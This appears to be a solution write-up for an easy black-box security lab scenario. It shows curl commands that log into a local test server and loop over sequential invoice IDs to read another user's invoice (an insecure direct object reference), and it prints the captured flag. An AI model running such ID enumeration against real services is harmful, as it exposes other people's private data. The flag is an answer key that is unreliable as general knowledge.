# Scenario 036 — IDOR sequential invoice ID

**Port:** 8036 · **Difficulty:** easy · **Mode:** black-box

```bash
curl -c c.txt -d 'username=alice&password=alice123' http://localhost:8036/login
curl -b c.txt http://localhost:8036/invoices    # {"invoices":[1024,1025]}
for i in $(seq 1020 1050); do
  curl -s -b c.txt "http://localhost:8036/invoice/$i" | grep -i flag && echo "id=$i"
done
```
Invoice 1042 contains `FLAG{06c5f39c458df6e80c7440bdf3e53021}`.
